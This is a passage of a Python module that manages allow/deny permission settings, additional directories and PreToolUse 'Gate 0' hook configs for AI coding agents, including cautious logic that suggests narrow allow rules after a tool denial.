    if not path.exists():
        return {}, False
    if path.is_dir():
        raise ValueError(f"settings path is a directory: {path}")
    raw = path.read_text(encoding="utf-8")
    try:
        parsed = json.loads(raw)
    except ValueError as exc:
        raise ValueError(f"corrupted settings JSON at {path}: {exc}") from exc
    if not isinstance(parsed, dict):
        raise ValueError(f"corrupted settings JSON at {path}: top-level value must be an object")
    return parsed, True


def _read_json_dict_safe(path: pathlib.Path) -> tuple[dict, bool]:
    """Read a JSON object tolerantly for non-mutating worker startup paths."""
    try:
        return _read_json_dict(path)
    except (OSError, ValueError):
        return {}, False


def _atomic_write_json(target: pathlib.Path, data: dict) -> None:
    target.parent.mkdir(parents=True, exist_ok=True)
    fd, tmp_name = tempfile.mkstemp(
        prefix=target.name + ".",
        suffix=".tmp",
        dir=str(target.parent),
    )
    tmp_path = pathlib.Path(tmp_name)
    try:
        with os.fdopen(fd, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(json.dumps(data, indent=2, ensure_ascii=False) + "\n")
        os.replace(tmp_path, target)
    except Exception:
        try:
            tmp_path.unlink(missing_ok=True)
        except OSError:
            pass
        raise


def _extract_string_list(raw) -> list[str]:
    if not isinstance(raw, list):
        return []
    return [item for item in raw if isinstance(item, str) and item.strip()]


def _extract_permissions_lists(data: dict) -> tuple[list[str], list[str], list[str]]:
    perms = data.get("permissions")
    if not isinstance(perms, dict):
        return [], [], []
    return (
        _extract_string_list(perms.get("allow")),
        _extract_string_list(perms.get("deny")),
        _extract_string_list(perms.get("additionalDirectories")),
    )


def _ensure_permissions_dict(data: dict, path: pathlib.Path) -> dict:
    if "permissions" not in data:
        data["permissions"] = {}
    perms = data["permissions"]
    if not isinstance(perms, dict):
        raise ValueError(f"corrupted settings JSON at {path}: 'permissions' must be an object")
    return perms


def get_permissions_snapshot(scope="user", cwd=None, user_path=None, agy_path=None) -> dict:
    """Return a sanitized permissions snapshot (never includes env/hooks/secrets)."""
    scope_clean, resolved_cwd, claude_path, agy_settings_path = _resolve_scope_and_paths(
        scope=scope, cwd=cwd, user_path=user_path, agy_path=agy_path
    )
    with _PERMISSIONS_LOCK:
        claude_data, claude_exists = _read_json_dict(claude_path)
        allow, deny, add_dirs = _extract_permissions_lists(claude_data)
        agy_data, agy_exists = _read_json_dict_safe(agy_settings_path)
        agy_allow, agy_deny, _ = _extract_permissions_lists(agy_data)

    return {
        "ok": True,
        "scope": scope_clean,
        "cwd": resolved_cwd,
        "settings_path": str(claude_path),
        "exists": claude_exists,
        "allow": allow,
        "deny": deny,
        "additional_directories": add_dirs,
        "protected_deny": list(PROTECTED_DENY_PATTERNS),
        "agy": {
            "settings_path": str(agy_settings_path),
            "exists": agy_exists,
            "allow": agy_allow,
            "deny": agy_deny,
        },
    }


def _parse_optional_field(val, field_name: str):
    if val is None:
        return None
    if not isinstance(val, str):
        raise ValueError(f"{field_name} must be a string")
    if _has_control_chars(val):
        raise ValueError(f"{field_name} must not contain control characters or newlines")
    cleaned = val.strip()
    return cleaned if cleaned else None


def _resolve_permission_target(target) -> str:
    """Provider-agnostic permission-target resolution (wp-4y0.70).

    An explicit ``"claude"`` / ``"agy"`` (any case) passes through unchanged.
    When the caller passed no target, the sibling resolver decides from
    config / detected provider CLIs (Antigravity/Neon active -> ``"agy"``;
    Claude only when configured or detected). ``""`` when there is no
    evidence at all — callers surface that as the invalid-target error rather
    than silently writing another vendor's settings file.
    """
    target_clean = str(target if target is not None else "").strip().lower()
    if target_clean:
        return target_clean
    try:
        import provider_defaults as _provider_defaults  # local import: sibling module, optional in isolation
        return _provider_defaults.resolve_default_permission_target()
    except Exception:
        return ""


def add_permission(
    scope="user",
    cwd=None,
    target=None,
    rule=None,
    directory=None,
    user_path=None,
    agy_path=None,
) -> dict:
    """Atomically add a rule and/or additional directory while preserving all unrelated keys."""
    target_clean = _resolve_permission_target(target)
    if target_clean not in VALID_TARGETS:
        raise ValueError("invalid target; expected 'claude' or 'agy'")

    scope_clean, resolved_cwd, claude_path, agy_settings_path = _resolve_scope_and_paths(
        scope=scope, cwd=cwd, user_path=user_path, agy_path=agy_path
    )

    raw_rule = _parse_optional_field(rule, "rule")
    raw_dir = _parse_optional_field(directory, "directory")
    if raw_rule is None and raw_dir is None:
        raise ValueError("at least one of 'rule' or 'directory' is required")
    if target_clean == "agy" and raw_dir is not None:
        raise ValueError("directory is only valid for target 'claude'")

    clean_rule = validate_rule(raw_rule) if raw_rule is not None else None
    clean_dir = validate_directory(raw_dir, must_exist=True) if raw_dir is not None else None

    target_path = agy_settings_path if target_clean == "agy" else claude_path

    with _PERMISSIONS_LOCK:
        data, _exists = _read_json_dict(target_path)
        perms = _ensure_permissions_dict(data, target_path)

        added_rule = None
        added_directory = None
        changed = False

        if clean_rule is not None:
            if "allow" in perms and not isinstance(perms["allow"], list):
                raise ValueError(f"corrupted settings JSON at {target_path}: 'permissions.allow' must be a list")
            allow_list = list(perms.get("allow") or [])
            if clean_rule not in allow_list:
                allow_list.append(clean_rule)
                perms["allow"] = allow_list
                added_rule = clean_rule
                changed = True

        if clean_dir is not None:
            if "additionalDirectories" in perms and not isinstance(perms["additionalDirectories"], list):
                raise ValueError(
                    f"corrupted settings JSON at {target_path}: 'permissions.additionalDirectories' must be a list"
                )
            dir_list = list(perms.get("additionalDirectories") or [])
            existing_keys = {_dir_dedupe_key(d) for d in dir_list if isinstance(d, str)}
            if _dir_dedupe_key(clean_dir) not in existing_keys:
                dir_list.append(clean_dir)
                perms["additionalDirectories"] = dir_list
                added_directory = clean_dir
                changed = True

        if changed:
            _atomic_write_json(target_path, data)

        snapshot = get_permissions_snapshot(
            scope=scope_clean, cwd=resolved_cwd or None, user_path=user_path, agy_path=agy_path
        )

    return {
        "ok": True,
        "added_rule": added_rule,
        "added_directory": added_directory,
        "duplicate": not changed,
        "snapshot": snapshot,
    }


def remove_permission(
    scope="user",
    cwd=None,
    target=None,
    rule=None,
    directory=None,
    user_path=None,
    agy_path=None,
) -> dict:
    """Remove a rule from permissions.allow and/or a directory from additionalDirectories.

    NEVER modifies permissions.deny.
    """
    target_clean = _resolve_permission_target(target)
    if target_clean not in VALID_TARGETS:
        raise ValueError("invalid target; expected 'claude' or 'agy'")

    scope_clean, resolved_cwd, claude_path, agy_settings_path = _resolve_scope_and_paths(
        scope=scope, cwd=cwd, user_path=user_path, agy_path=agy_path
    )

    raw_rule = _parse_optional_field(rule, "rule")
    raw_dir = _parse_optional_field(directory, "directory")
    if raw_rule is None and raw_dir is None:
        raise ValueError("at least one of 'rule' or 'directory' is required")
    if target_clean == "agy" and raw_dir is not None:
        raise ValueError("directory is only valid for target 'claude'")

    clean_rule = validate_rule(raw_rule, allow_protected=True) if raw_rule is not None else None
    clean_dir = validate_directory(raw_dir, must_exist=False) if raw_dir is not None else None

    target_path = agy_settings_path if target_clean == "agy" else claude_path

    with _PERMISSIONS_LOCK:
        data, exists = _read_json_dict(target_path)
        removed = False
        if exists and isinstance(data.get("permissions"), dict):
            perms = data["permissions"]
            if clean_rule is not None and isinstance(perms.get("allow"), list):
                orig = perms["allow"]
                filtered = [item for item in orig if item != clean_rule]
                if len(filtered) != len(orig):
                    perms["allow"] = filtered
                    removed = True
            if clean_dir is not None and isinstance(perms.get("additionalDirectories"), list):
                orig_dirs = perms["additionalDirectories"]
                want_key = _dir_dedupe_key(clean_dir)
                raw_key = _dir_dedupe_key(raw_dir)
                filtered_dirs = [
                    item
                    for item in orig_dirs
                    if not (isinstance(item, str) and _dir_dedupe_key(item) in (want_key, raw_key))
                ]
                if len(filtered_dirs) != len(orig_dirs):
                    perms["additionalDirectories"] = filtered_dirs
                    removed = True
            if removed:
                _atomic_write_json(target_path, data)
        elif exists and "permissions" in data and not isinstance(data.get("permissions"), dict):
            raise ValueError(f"corrupted settings JSON at {target_path}: 'permissions' must be an object")

        snapshot = get_permissions_snapshot(
            scope=scope_clean, cwd=resolved_cwd or None, user_path=user_path, agy_path=agy_path
        )

    return {
        "ok": True,
        "removed": removed,
        "snapshot": snapshot,
    }


def get_effective_additional_dirs(cwd=None, extra_dirs=None, user_path=None, max_dirs=20) -> list[str]:
    """Union valid existing additionalDirectories from user settings, project local settings, and extra_dirs."""
    candidates = []
    u_path = pathlib.Path(user_path) if user_path is not None else CLAUDE_USER_SETTINGS_PATH
    u_data, _ = _read_json_dict_safe(u_path)
    _, _, u_dirs = _extract_permissions_lists(u_data)
    candidates.extend(u_dirs)

    cwd_key = None
    if cwd:
        try:
            cwd_resolved = pathlib.Path(str(cwd)).expanduser().resolve()
            if cwd_resolved.is_dir():
                cwd_key = _dir_dedupe_key(str(cwd_resolved))
                p_data, _ = _read_json_dict_safe(cwd_resolved / ".claude" / "settings.local.json")
                _, _, p_dirs = _extract_permissions_lists(p_data)
                candidates.extend(p_dirs)
        except OSError:
            pass

    if extra_dirs:
        candidates.extend(extra_dirs)

    out = []
    seen = set()
    limit = max(0, int(max_dirs))
    for raw in candidates:
        if len(out) >= limit:
            break
        if not isinstance(raw, str):
            continue
        try:
            norm = validate_directory(raw, must_exist=True)
        except ValueError:
            continue
        key = _dir_dedupe_key(norm)
        if cwd_key and key == cwd_key:
            continue
        if key in seen:
            continue
        seen.add(key)
        out.append(norm)
    return out


def build_merged_permissions_settings(base_env=None, cwd=None, user_path=None) -> dict:
    """Build merged permissions settings payload for CCR/local without leaking user env secrets."""
    u_path = pathlib.Path(user_path) if user_path is not None else CLAUDE_USER_SETTINGS_PATH
    u_data, _ = _read_json_dict_safe(u_path)
    u_allow, u_deny, _ = _extract_permissions_lists(u_data)

    p_allow, p_deny = [], []
    if cwd:
        try:
            cwd_resolved = pathlib.Path(str(cwd)).expanduser().resolve()
            if cwd_resolved.is_dir():
                p_data, _ = _read_json_dict_safe(cwd_resolved / ".claude" / "settings.local.json")
                p_allow, p_deny, _ = _extract_permissions_lists(p_data)
        except OSError:
            pass

    allow_merged = []
    seen_allow = set()
    for raw_rule in list(u_allow) + list(p_allow):
        try:
            clean = validate_rule(raw_rule)
        except ValueError:
            continue
        if clean not in seen_allow:
            seen_allow.add(clean)
            allow_merged.append(clean)

    deny_merged = []
    seen_deny = set()
    for raw_rule in list(PROTECTED_DENY_PATTERNS) + list(u_deny) + list(p_deny):
        if not isinstance(raw_rule, str) or _has_control_chars(raw_rule):
            continue
        cleaned = raw_rule.strip()
        if cleaned and cleaned not in seen_deny:
            seen_deny.add(cleaned)
            deny_merged.append(cleaned)

    add_dirs = get_effective_additional_dirs(cwd=cwd, user_path=user_path)

    payload = {
        "permissions": {
            "allow": allow_merged,
            "deny": deny_merged,
            "additionalDirectories": add_dirs,
        }
    }
    if base_env is not None:
        payload["env"] = dict(base_env)
    return payload


def get_permissions_fingerprint(cwd=None, user_path=None) -> str:
    """Return a deterministic digest of merged (allow, deny, additionalDirectories) for (user_path, cwd)."""
    merged = build_merged_permissions_settings(base_env=None, cwd=cwd, user_path=user_path)
    perms = merged.get("permissions") or {}
    canonical = json.dumps(
        {
            "allow": perms.get("allow") or [],
            "deny": perms.get("deny") or [],
            "additionalDirectories": perms.get("additionalDirectories") or [],
        },
        sort_keys=True,
        separators=(",", ":"),
        ensure_ascii=False,
    )
    return hashlib.sha256(canonical.encode("utf-8")).hexdigest()[:24]


def resolve_gate0_hook_path(repo_root=None) -> pathlib.Path:
    """Resolve ``<repo_root>/hooks/pretooluse-gate0.py``."""
    base = (
        pathlib.Path(repo_root)
        if repo_root is not None
        else pathlib.Path(__file__).resolve().parent.parent.parent
    )
    return base / "hooks" / GATE0_HOOK_FILENAME


def build_gate0_hook_config(hook_path=None, python_exe=None, timeout=10) -> dict:
    """Return Claude Code ``hooks`` config enforcing the Gate 0 PreToolUse hook."""
    py = str(python_exe or sys.executable).replace("\\", "/")
    hp = str(hook_path or resolve_gate0_hook_path()).replace("\\", "/")
    return {
        "PreToolUse": [
            {
                "matcher": ".*",
                "hooks": [
                    {
                        "type": "command",
                        "command": f'"{py}" "{hp}"',
                        "timeout": int(timeout),
                    }
                ],
            }
        ]
    }


def build_isolated_gate0_settings(
    base_env=None,
    cwd=None,
    hook_path=None,
    python_exe=None,
    policy_path=None,
    timeout=10,
    api_key_helper=None,
) -> dict:
    """Build minimal isolated Gate 0 settings JSON without ambient user allow rules."""
    del cwd  # Reserved for caller symmetry; never merges ambient project/user allow rules.
    payload = {
        "permissions": {
            "deny": list(PROTECTED_DENY_PATTERNS),
        },
        "hooks": build_gate0_hook_config(
            hook_path=hook_path,
            python_exe=python_exe,
            timeout=timeout,
        ),
    }
    env_map = {}
    if base_env:
        env_map.update(dict(base_env))
    if policy_path:
        env_map["WOLFEPACK_GATE0_POLICY_PATH"] = str(policy_path)
    if env_map:
        payload["env"] = env_map
    if api_key_helper and str(api_key_helper).strip():
        payload["apiKeyHelper"] = str(api_key_helper).strip()
    return payload


def write_gate0_fallback_policy(cwd, extra_dirs=None, presets=None) -> str:
    """Write a temp Gate 0 fallback policy JSON scoped to ``cwd`` and return its path."""
    payload = {
        "root_cwd": str(cwd),
        "isolation_mode": "write_fenced",
        "extra_dirs": list(extra_dirs or []),
        "permission_delegation": {
            # wp-h9q.7: the fallback policy is an unbound bootstrap artifact, not a
            # configured project — it keeps the conservative legacy strict_allowlist
            # gating (preset/allow-list parity) instead of the autonomous default.
            "gate0_mode": "strict_allowlist",
            "presets": list(
                presets or ("git-readonly", "python-dev", "go-dev", "web-deno-node")
            )
        },
    }
    fd, tmp_name = tempfile.mkstemp(prefix="wolfeden-gate0-policy-", suffix=".json")
    try:
        with os.fdopen(fd, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(json.dumps(payload, indent=2, ensure_ascii=False) + "\n")
        return tmp_name
    except Exception:
        try:
            os.unlink(tmp_name)
        except OSError:
            pass
        raise


def write_isolated_gate0_settings(
    base_env=None,
    cwd=None,
    hook_path=None,
    python_exe=None,
    policy_path=None,
    timeout=10,
    api_key_helper=None,
) -> str:
    """Write isolated Gate 0 settings JSON to a system temp file and return its path."""
    payload = build_isolated_gate0_settings(
        base_env=base_env,
        cwd=cwd,
        hook_path=hook_path,
        python_exe=python_exe,
        policy_path=policy_path,
        timeout=timeout,
        api_key_helper=api_key_helper,
    )
    fd, tmp_name = tempfile.mkstemp(prefix="wolfeden-gate0-settings-", suffix=".json")
    try:
        with os.fdopen(fd, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(json.dumps(payload, indent=2, ensure_ascii=False) + "\n")
        return tmp_name
    except Exception:
        try:
            os.unlink(tmp_name)
        except OSError:
            pass
        raise


def write_temp_permissions_settings(
    base_env=None,
    cwd=None,
    user_path=None,
    *,
    include_gate0_hook=False,
    hook_path=None,
    python_exe=None,
    timeout=10,
) -> str:
    """Write merged permissions settings to a temp UTF-8 LF JSON file and return its path."""
    payload = build_merged_permissions_settings(base_env=base_env, cwd=cwd, user_path=user_path)
    if include_gate0_hook:
        payload["hooks"] = build_gate0_hook_config(
            hook_path=hook_path,
            python_exe=python_exe,
            timeout=timeout,
        )
    fd, tmp_name = tempfile.mkstemp(prefix="wolfeden-settings-", suffix=".json")
    try:
        with os.fdopen(fd, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(json.dumps(payload, indent=2, ensure_ascii=False) + "\n")
        return tmp_name
    except Exception:
        try:
            os.unlink(tmp_name)
        except OSError:
            pass
        raise


def is_permission_denial_text(text) -> bool:
    """Return True only when tool_result error text indicates a Claude/harness tool-permission refusal."""
    if not isinstance(text, str) or not text.strip():
        return False
    low = text.lower()
    if any(ind in low for ind in _OS_ERROR_INDICATORS):
        return False
    if any(phrase in low for phrase in _DENIAL_PHRASES):
        return True
    return False


def _is_within_dir(child: pathlib.Path, parent_str) -> bool:
    if not parent_str:
        return False
    try:
        p = pathlib.Path(str(parent_str)).expanduser().resolve()
        c = child.resolve()
    except OSError:
        return False
    if os.name == "nt":
        c_str = str(c).replace("\\", "/").rstrip("/").lower()
        p_str = str(p).replace("\\", "/").rstrip("/").lower()
        return c_str == p_str or c_str.startswith(p_str + "/")
    return c == p or p in c.parents


def _infer_tool_from_message(message: str) -> str:
    low = (message or "").lower()
    if "powershell" in low:
        return "PowerShell"
    if "bash" in low or "run command" in low or "shell command" in low:
        return "Bash"
    if "permissions to edit" in low or "permission to edit" in low:
        return "Edit"
    if "permissions to write" in low or "permission to write" in low:
        return "Write"
    if "permissions to read" in low or "permission to read" in low:
        return "Read"
    if "permissions to search" in low or "grep" in low:
        return "Grep"
    if "glob" in low:
        return "Glob"
    if _SKILL_MSG_RE.search(message or ""):
        return "Skill"
    return ""


def _extract_path_from_message(message: str) -> str:
    if not message:
        return ""
    m_win = _WIN_PATH_RE.search(message)
    if m_win:
        return m_win.group(0).rstrip(".,;:!?)'\"")
    m_pos = _POSIX_PATH_RE.search(message)
    if m_pos:
        return m_pos.group(1).rstrip(".,;:!?)'\"")
    return ""


def _extract_command_from_message(message: str) -> str:
    if not message:
        return ""
    m_bt = _BACKTICK_CMD_RE.search(message)
    if m_bt:
        return m_bt.group(1).strip()
    return ""


def _split_shell_chain(command: str) -> list[str]:
    """Split a shell command on unquoted &&, ||, ;, or | into non-empty segments, failing closed on malformed chains or unquoted escapes."""
    segments = []
    buf = []
    quote = None
    i = 0
    n = len(command)
    saw_trailing_sep = False
    while i < n:
        ch = command[i]
        if quote:
            buf.append(ch)
            if ch == quote:
                quote = None
            elif ch == "\\" and quote == '"' and i + 1 < n:
                i += 1
                buf.append(command[i])
            i += 1
            continue
        if ch == "\\":
            if i + 1 >= n or command[i + 1] in ("'", '"', ";", "|", "&", "\\"):
                return []
            buf.append(ch)
            i += 1
            continue
        if ch in ("'", '"'):
            quote = ch
            buf.append(ch)
            i += 1
            continue
        if ch == ";" or ch == "|":
            seg = "".join(buf).strip()
            if not seg:
                return []
            segments.append(seg)
            buf = []
            if ch == "|" and i + 1 < n and command[i + 1] == "|":
                i += 2
                saw_trailing_sep = True
            else:
                i += 1
                saw_trailing_sep = (ch == "|")
            continue
        if ch == "&" and i + 1 < n and command[i + 1] == "&":
            seg = "".join(buf).strip()
            if not seg:
                return []
            segments.append(seg)
            buf = []
            i += 2
            saw_trailing_sep = True
            continue
        buf.append(ch)
        i += 1
    if quote is not None:
        return []
    tail = "".join(buf).strip()
    if tail:
        segments.append(tail)
    elif saw_trailing_sep:
        return []
    return segments


def _parse_shell_segment(segment: str, *, posix_mode: bool = True):
    """Parse one shell segment into (exe_base, exe_stem, tokens) or None if unsafe/invalid."""
    cleaned = _BENIGN_REDIRECT_RE.sub(" ", segment).strip()
    if not cleaned:
        return None
    # Reject command substitution, remaining redirections, lone background '&', or newlines.
    if _UNSAFE_SHELL_META_RE.search(cleaned) or "&" in cleaned:
        return None
    # POSIX shlex would eat Windows separators (C:\code\x -> C:codex), silently moving a path
    # inside the fence; tokenize those segments with backslashes preserved.
    if re.search(r"[A-Za-z]:\\", cleaned):
        posix_mode = False
    raw_first = cleaned.split(None, 1)[0].strip("\"'")
    if "\\" in raw_first and not _WIN_EXPLICIT_PATH_RE.match(raw_first):
        return None
    effective_posix = False if "\\" in raw_first else posix_mode
    try:
        tokens = shlex.split(cleaned, posix=effective_posix)
    except ValueError:
        return None
    tokens = [t.strip("\"'") for t in tokens if t and t.strip("\"'")]
    if not tokens:
        return None
    exe = tokens[0]
    if not exe or exe.startswith("-") or "=" in exe or not _SAFE_TOKEN_RE.match(exe):
        return None
    if "\\" in exe and not _WIN_EXPLICIT_PATH_RE.match(exe):
        return None
    exe_base = pathlib.PurePath(exe.replace("\\", "/")).name
    if not exe_base:
        return None
    exe_stem = _EXE_SUFFIX_RE.sub("", exe_base.lower())
    if not exe_stem:
        return None
    return exe_base, exe_stem, tokens


def _suggest_shell_rule(tool_name: str, command: str):
    if not command or _has_control_chars(command):
        return None
    if is_protected_secret_target(command):
        return None
    if re.search(r"[`]|(?:\$\()|(?:<\()|(?:>\()|[\r\n]", command):
        return None

    segments = _split_shell_chain(command)
    if not segments:
        return None

    low_tool = (tool_name or "").strip().lower()
    posix_mode = low_tool != "powershell"
    is_chained = len(segments) > 1
    parsed_segments = []
    for seg in segments:
        parsed = _parse_shell_segment(seg, posix_mode=posix_mode)
        if parsed is None:
            return None
        exe_base, exe_stem, tokens = parsed
        if exe_stem in _RAW_SHELL_EXES:
            return None
        if is_chained and (exe_stem in _DESTRUCTIVE_CHAIN_EXES or exe_stem in _CHAIN_WRAPPER_EXES):
            return None
        parsed_segments.append((exe_base, exe_stem, tokens))

    chosen = None
    for idx, (exe_base, exe_stem, tokens) in enumerate(parsed_segments):
        if is_chained and exe_stem in _CHAIN_PRELUDE_EXES and idx + 1 < len(parsed_segments):
            continue
        chosen = (exe_base, exe_stem, tokens)
        break
    if chosen is None:
        return None

    exe_base, exe_stem, tokens = chosen
    # Build a tight prefix: e.g. "git status", "python -m unittest", "deno task", or "<exe>".
    prefix_parts = [exe_base]
    if len(tokens) >= 3 and exe_stem in ("python", "python3", "py") and tokens[1] == "-m" and _SAFE_SUBCMD_RE.match(tokens[2]):
        prefix_parts = [exe_base, "-m", tokens[2]]
    elif len(tokens) >= 3 and exe_stem == "deno" and tokens[1] == "task" and _SAFE_SUBCMD_RE.match(tokens[2]):
        prefix_parts = [exe_base, "task", tokens[2]]
    elif len(tokens) >= 2 and _SAFE_SUBCMD_RE.match(tokens[1]) and "/" not in tokens[1] and "\\" not in tokens[1]:
        prefix_parts = [exe_base, tokens[1]]

    if low_tool == "powershell":
        rule_tool = "PowerShell"
    elif low_tool == "run_command" and "-" in exe_base and exe_base[0].isupper():
        rule_tool = "PowerShell"
    else:
        rule_tool = "Bash"

    candidate = f"{rule_tool}({' '.join(prefix_parts)}:*)"
    try:
        return validate_rule(candidate)
    except ValueError:
        return None


def _suggest_skill_rule(tool_input, message: str):
    raw_name = ""
    from_message = False
    if isinstance(tool_input, dict):
        for k in ("skill", "skill_name", "name"):
            v = tool_input.get(k)
            if isinstance(v, str) and v.strip():
                raw_name = v.strip()
                break
    if not raw_name and message:
        m = _SKILL_MSG_RE.search(message)
        if m:
            raw_name = m.group(1).strip()
            from_message = True
    if not raw_name:
        return None
    if from_message and len(raw_name) > 1 and raw_name[-1] in ".,;)" and not raw_name.endswith(".."):
        raw_name = raw_name[:-1]
    skill_name = raw_name.lstrip("/").strip()
    if (
        not skill_name
        or ".." in skill_name
        or "*" in skill_name
        or "?" in skill_name
        or _has_control_chars(skill_name)
        or not _SAFE_SKILL_NAME_RE.match(skill_name)
        or is_protected_secret_target(skill_name)
    ):
        return None
    try:
        return validate_rule(f"Skill({skill_name})")
    except ValueError:
        return None


def _collect_nested_strings(
    obj,
    out: list[str],
    *,
    _depth: int = 0,
    _max_depth: int = 8,
    _max_items: int = 200,
) -> None:
    if _depth > _max_depth or len(out) >= _max_items:
        return
    if isinstance(obj, str):
        s = obj.strip()
        if s:
            out.append(s)
    elif isinstance(obj, dict):
        for k, v in obj.items():
            if len(out) >= _max_items:
                break
            if isinstance(k, str) and k.strip():
                out.append(k.strip())
            _collect_nested_strings(v, out, _depth=_depth + 1, _max_depth=_max_depth, _max_items=_max_items)
    elif isinstance(obj, (list, tuple, set)):
        for item in obj:
            if len(out) >= _max_items:
                break
            _collect_nested_strings(item, out, _depth=_depth + 1, _max_depth=_max_depth, _max_items=_max_items)


def suggest_denial_fix(tool_name, tool_input, message="", cwd=None) -> dict:
    """Suggest a safe allow rule and/or additional directory for a refused tool call."""
    raw_tool = str(tool_name or "").strip()
    msg = str(message or "").strip()
    inferred_tool = raw_tool or _infer_tool_from_message(msg)
    low_tool = inferred_tool.lower()

    path_val = ""
    cmd_val = ""
    url_val = ""
    skill_val = ""
    input_strings = []
    if isinstance(tool_input, dict):
        for k in ("file_path", "path", "Path", "TargetFile", "AbsolutePath", "SearchPath", "directory", "cwd"):
            v = tool_input.get(k)
            if isinstance(v, str) and v.strip():
                path_val = v.strip()
                break
        for k in ("command", "CommandLine", "cmd"):
            v = tool_input.get(k)
            if isinstance(v, str) and v.strip():
                cmd_val = v.strip()
                break
        for k in ("url", "Url"):
            v = tool_input.get(k)
            if isinstance(v, str) and v.strip():
                url_val = v.strip()
                break
        for k in ("skill", "skill_name", "name"):
            v = tool_input.get(k)
            if isinstance(v, str) and v.strip():
                skill_val = v.strip()
                break
        if low_tool in _WRITE_FILE_TOOLS:
            _collect_write_tool_path_strings(tool_input, input_strings, low_tool=low_tool)
        else:
            _collect_nested_strings(tool_input, input_strings)
    elif isinstance(tool_input, (list, tuple, set, str)):
        if low_tool in _WRITE_FILE_TOOLS:
            _collect_write_tool_path_strings(tool_input, input_strings, low_tool=low_tool)
        else:
            _collect_nested_strings(tool_input, input_strings)

    if low_tool != "skill":
        if not path_val and low_tool not in _SHELL_TOOLS:
            path_val = _extract_path_from_message(msg)
        if not cmd_val and (low_tool in _SHELL_TOOLS or not path_val):
            cmd_val = _extract_command_from_message(msg)

    target_summary = (skill_val if low_tool == "skill" else "") or path_val or cmd_val or url_val
    if not target_summary and msg:
        first_line = next((ln.strip() for ln in msg.splitlines() if ln.strip()), "")
        target_summary = first_line[:160]
    elif target_summary:
        target_summary = target_summary[:160]
    else:
        target_summary = inferred_tool

    # Check protected secret targets across every extracted field and message.
    check_texts = [path_val, cmd_val, msg] + input_strings
    if any(is_protected_secret_target(t) for t in check_texts if t):
        return {
            "tool_name": inferred_tool or "Read",
            "suggested_rule": None,
            "suggested_directory": None,
            "protected_blocked": True,
            "target_summary": target_summary,
        }

    # File tools -> suggest parent directory and scoped directory glob rule.
    if low_tool in _FILE_TOOL_CANONICAL or (not inferred_tool and path_val):
        rule_tool = _FILE_TOOL_CANONICAL.get(low_tool, "Read")
        suggested_dir = None
        suggested_rule = None
        if path_val and not _has_control_chars(path_val) and not path_val.startswith("-"):
            try:
                p = pathlib.Path(path_val).expanduser()
                cand_dir = None
                if p.exists() and p.is_dir():
                    cand_dir = p.resolve()
                elif p.parent.exists() and p.parent.is_dir():
                    cand_dir = p.parent.resolve()
                elif p.parent.parent.exists() and p.parent.parent.is_dir():
                    cand_dir = p.parent.parent.resolve()
                if cand_dir is not None:
                    try:
                        norm_dir = validate_directory(str(cand_dir), must_exist=True)
                    except ValueError:
                        norm_dir = None
                    if norm_dir:
                        if not _is_within_dir(cand_dir, cwd):
                            suggested_dir = norm_dir
                        cand_rule = f"{rule_tool}({norm_dir}/**)"
                        try:
                            suggested_rule = validate_rule(cand_rule)
                        except ValueError:
                            suggested_rule = None
            except OSError:
                pass
        return {
            "tool_name": inferred_tool or rule_tool,
            "suggested_rule": suggested_rule,
            "suggested_directory": suggested_dir,
            "protected_blocked": False,
            "target_summary": target_summary,
        }

    # Skill tool -> Skill(<name>) when skill name is safe.
    if low_tool == "skill":
        suggested_rule = _suggest_skill_rule(tool_input, msg)
        return {
            "tool_name": inferred_tool or "Skill",
            "suggested_rule": suggested_rule,
            "suggested_directory": None,
            "protected_blocked": False,
            "target_summary": target_summary,
        }

    # Shell tools -> tight prefix rule, never blanket wildcard, raw shells, or destructive chains.
    if low_tool in _SHELL_TOOLS:
        suggested_rule = _suggest_shell_rule(inferred_tool, cmd_val)
        return {
            "tool_name": inferred_tool,
            "suggested_rule": suggested_rule,
            "suggested_directory": None,
            "protected_blocked": False,
            "target_summary": target_summary,
        }

    # MCP or WebFetch tools.
    suggested_rule = None
    if inferred_tool.startswith("mcp__"):
        try:
            suggested_rule = validate_rule(inferred_tool)
        except ValueError:
            suggested_rule = None
    elif low_tool == "webfetch" and url_val:
        try:
            host = urllib.parse.urlsplit(url_val).hostname or ""
            if host:
                suggested_rule = validate_rule(f"WebFetch(domain:{host})")
        except ValueError:
            suggested_rule = None

    return {
        "tool_name": inferred_tool or "Tool",
        "suggested_rule": suggested_rule,
        "suggested_directory": None,
        "protected_blocked": False,
        "target_summary": target_summary,
    }


# --- Track 1 M2: shared project fence + 3-Tier Delegated Permission Engine ---------


def _now_iso() -> str:
    return datetime.datetime.now(datetime.timezone.utc).replace(microsecond=0).isoformat().replace("+00:00", "Z")


def _resolve_fence_path(target_path, *, cwd=None, project=None) -> pathlib.Path:
    """Resolve a fence target against cwd, then the project root, using a non-strict resolve."""
    raw = str(target_path or "").strip()
    if not raw:
        base = str(cwd or "").strip()
        raw = base or "."
    candidate = pathlib.Path(raw).expanduser()
    if not candidate.is_absolute():
        base = str(cwd or "").strip()
        if not base and isinstance(project, dict):
            base = str(project.get("root_cwd") or project.get("cwd") or "").strip()
        if base:
            candidate = pathlib.Path(base).expanduser() / candidate
    try:
        return candidate.resolve(strict=False)
    except (OSError, RuntimeError, ValueError):
        return pathlib.Path(os.path.abspath(str(candidate)))


def _normalize_path_key(path_str) -> str:
    norm = str(path_str or "").replace("\\", "/").rstrip("/")
    return norm.lower() if os.name == "nt" else norm


def _path_within(child, parent_str) -> bool:
    """Prefix-safe containment check that tolerates non-existent targets."""
    if not parent_str:
        return False
    try:
        return _is_within_dir(pathlib.Path(child), parent_str)
    except (OSError, RuntimeError, ValueError):
        return False


def _scratch_dir_roots() -> list[str]:
    roots = []
    tmp = ""
    try:
        tmp = str(pathlib.Path(tempfile.gettempdir()).resolve(strict=False))
    except (OSError, RuntimeError, ValueError):
        tmp = ""
    if tmp:
        for name in _SCRATCH_DIR_NAMES:
            roots.append(str(pathlib.Path(tmp) / name))
    env_scratch = str(os.environ.get("WOLFEDEN_SCRATCH_DIR") or "").strip()
    if env_scratch:
        roots.append(env_scratch)
    return roots


def _is_wolfeden_scratch_target(resolved: pathlib.Path) -> bool:
    """True only for known WolfeDen scratch/handoff locations, never arbitrary temp subdirs."""
    for root in _scratch_dir_roots():
        if _path_within(resolved, root):
            return True
    try:
        tmp = pathlib.Path(tempfile.gettempdir()).resolve(strict=False)
    except (OSError, RuntimeError, ValueError):
        tmp = None
